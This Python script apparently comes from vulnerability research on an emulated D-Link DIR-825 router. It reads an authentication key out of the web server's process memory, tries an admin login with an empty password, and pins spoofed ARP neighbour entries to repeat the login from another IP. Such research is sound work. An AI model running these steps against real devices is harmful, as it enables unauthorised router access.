import base64, http.client, json, subprocess, urllib.parse
from pathlib import Path
from mango.dynamic import dir825_scenarios as sc
res=json.load(open('/tmp/dir825-arp-adapter-result.json'))
pid=None
for h in res.get('history') or []:
    if (h.get('step') or {}).get('kind')=='start_process':
        pid=(h.get('result') or {}).get('pid')
print('httpd_pid',pid)
def memkey():
    try:
        bias=sc._qemu_bias(pid)
        with open(f'/proc/{pid}/mem','rb',0) as f:
            f.seek(bias+sc.AUTH_KEY_ADDRESS); b=f.read(17)
        return {'bias':hex(bias),'hex':b.hex(),'ascii':b.decode('ascii','replace')}
    except Exception as e:
        return {'error':repr(e)}
def request(host, src, method, path, body=None, cookie=None, timeout=4):
    conn=http.client.HTTPConnection(host,80,timeout=timeout,source_address=(src,0))
    headers={}
    if body is not None:
        headers['Content-Type']='application/x-www-form-urlencoded'
        headers['Content-Length']=str(len(body.encode()))
    if cookie: headers['Cookie']=cookie
    conn.request(method,path,body=body,headers=headers)
    r=conn.getresponse(); data=r.read(); hs=r.getheaders(); conn.close()
    return {'status':r.status,'len':len(data),'headers':dict(hs),'body_head':data[:320].decode('latin-1','replace'),'cookies':[v for k,v in hs if k.lower()=='set-cookie']}
def login(host, src, user='admin'):
    form={'html_response_page':'login.asp','login_name':base64.b64encode(user.encode()).decode(),'login_pass':'','graph_id':'','alert_id':'0','graph_code':'','login':''}
    return request(host,src,'POST','/login.cgi',urllib.parse.urlencode(form))
out={}
print('key before login',memkey())
out['baseline_login']=login('127.0.0.1','127.0.0.1')
print('baseline login',json.dumps(out['baseline_login'],ensure_ascii=False)[:500])
out['baseline_index']=request('127.0.0.1','127.0.0.1','GET','/index.asp')
print('baseline index',json.dumps(out['baseline_index'],ensure_ascii=False)[:500])
print('key after baseline login',memkey())
subprocess.run(['ip','addr','add','192.168.0.2/24','dev','br0'],capture_output=True,text=True)
subprocess.run(['ip','neigh','replace','192.168.0.2','lladdr','00:11:22:33:44:55','nud','permanent','dev','br0'],capture_output=True,text=True)
subprocess.run(['ip','neigh','replace','192.168.0.1','lladdr','26:cc:d0:8a:14:15','nud','permanent','dev','br0'],capture_output=True,text=True)
print('neigh',subprocess.run(['ip','neigh','show'],capture_output=True,text=True).stdout)
out['neighbor_login']=login('192.168.0.1','192.168.0.2')
print('neighbor login',json.dumps(out['neighbor_login'],ensure_ascii=False)[:500])
out['neighbor_index']=request('192.168.0.1','192.168.0.2','GET','/index.asp')
print('neighbor index',json.dumps(out['neighbor_index'],ensure_ascii=False)[:500])
out['key_after_neighbor']=memkey()
print('key after neighbor login',out['key_after_neighbor'])
Path('/tmp/dir825-arp-experiment.json').write_text(json.dumps(out,ensure_ascii=False,indent=2),encoding='utf-8')
